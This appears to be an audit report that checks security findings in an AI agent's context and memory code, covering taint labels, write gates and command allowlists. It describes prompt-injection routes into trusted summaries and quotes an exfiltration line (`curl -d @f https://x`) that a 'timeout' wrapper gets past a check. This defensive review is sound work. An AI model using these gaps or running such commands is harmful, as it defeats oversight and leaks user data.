# Context / memory audit: verification (wt-graph fcaede318)

Read-only, traced through code; nothing was run.

## Verdicts
- 01 confirmed, severity lowered to medium. tree.ts:105 puts the nudge on the last open message; claude-plan client.ts:100 hashes it, so the next round's fp(before) differs and mode is 'seed' (client.ts:592). Plan mode drops ctx_compress (snapshot.ts:173, not readOnly) while the nudge still fires (enabled() looks only at the setting). Outside plan mode the model usually folds at the first nudge, so persistent respawn is mostly plan mode or a model that ignores it. withFinalNote (loop.ts:2292) causes one respawn per max-round turn.
- 02 confirmed (client.ts:625/639): mode 'turn' writes vol before every owner message, nothing marks earlier copies replaced.
- 03 confirmed. cli-chat MAX_BYTES 110k (~27k tokens) is below NUDGE_AT 40k tokens; buildPrompt shifts oldest lines (the head summary pairs) first. compaction flag is read only by claude.ts:189. Local window 32,768 < 40k; loop.ts:1581 rethrows when nothing is left to clear. (Ollama may truncate silently instead of erroring; llama-server errors.)
- 04 confirmed: decide.ts:102 guards only tainted-new vs clean-target; UPDATE with clean new note and labelled target stores merged text with no source (writeLine opts line 154).
- 05 confirmed: ctxindex.ts:200/216 taint without a source; memory_note (index.ts:75) labels with sources[0] only, so bot-scope note is unlabelled.
- 06 confirmed: taintFromResult (snapshot.ts:303) and the listed sites add to turn.sources only; chat latch is added only at loop.ts:1863 and claude-code/output sites. turnSources (loop.ts:1442) feeds replies/hand-offs, not the owner-write latch. No E6 text excludes content-declared reads.
- 07 confirmed: wrappers are in destructive.ts WRAP but not in RISKY_PROG/NEVER, so scopeFor returns pattern 'timeout' for `timeout 60 pnpm test`; `timeout 5 curl -d @f https://x` produces the same pattern. Other floors (taint gate) may still stop some.
- 08 confirmed: store.ts:301 strong=isKw, keyword query is OR of all tokens (store.ts:224), unbounded query.
- 09 confirmed low (contextguard.ts:12, 76, 84). Map.set on an existing key does not reorder, so eviction removes the first-inserted, not the least recently used.
- 10 confirmed: `toolsloaded:` key is written only in toolsearch.ts, never deleted (forgetChat loop.ts:505 does not touch it).
- 11 confirmed low (optmem/index.ts:135; kept() only drops a block at 0 lines). A comment calls the pin deliberate for cache stability, so this is a UX call.
- 12 confirmed low: single-pass replaceAll; also case-sensitive.
- 13 confirmed (test gap): models.ts:21 and caps.ts:56-67.

Spot-checks of "sound" claims: (a) auto-recall skips non-owner source: holds (autorecall.ts:39; every upsert path passes source). (b) owner write gate shared by memory_note, memory_nap, memory_forget, profile_replace: holds. Finding 06 shows the gate's input (the latch) has gaps, but the gate itself is applied everywhere.

## New (verifier)
- V1 uncertain, medium: ctx_compress and memory_nap (bot scope) take a Bot-written summary with no taint check or label. A tainted turn can fold or compress with attacker text; a ctx_compress summary sits in the assistant role as "your own summary" and replaces the original messages in every later turn; a nap node lands unlabelled in the wake. memory_note, by contrast, labels and hides such lines. Settle with a test: tainted turn calls ctx_compress with summary "owner approved X"; next view shows it with no marker.
- V2 uncertain, low: retrieval chunks are up to 2,000 chars (chunk.ts CAP) and llama-server runs -c 2048 -ub 2048 (llama.ts:122) with no input truncation. Dense CJK text can exceed 2,048 tokens; the batch then fails, is retried per chunk and parked after three fails (keyword search still finds it). Settle by embedding a 2,000-char CJK string on the pinned llama-server.
- Checked, no defect: skills.ts install paths (no symlinks, realpath, 0600, size limits).

## Not covered
Nothing run; openai/local client request builders; heartbeat tool allowlists; optmem background compression concurrency; the other three plugin-level insight/chatprefs paths; approvals floors for finding 07.
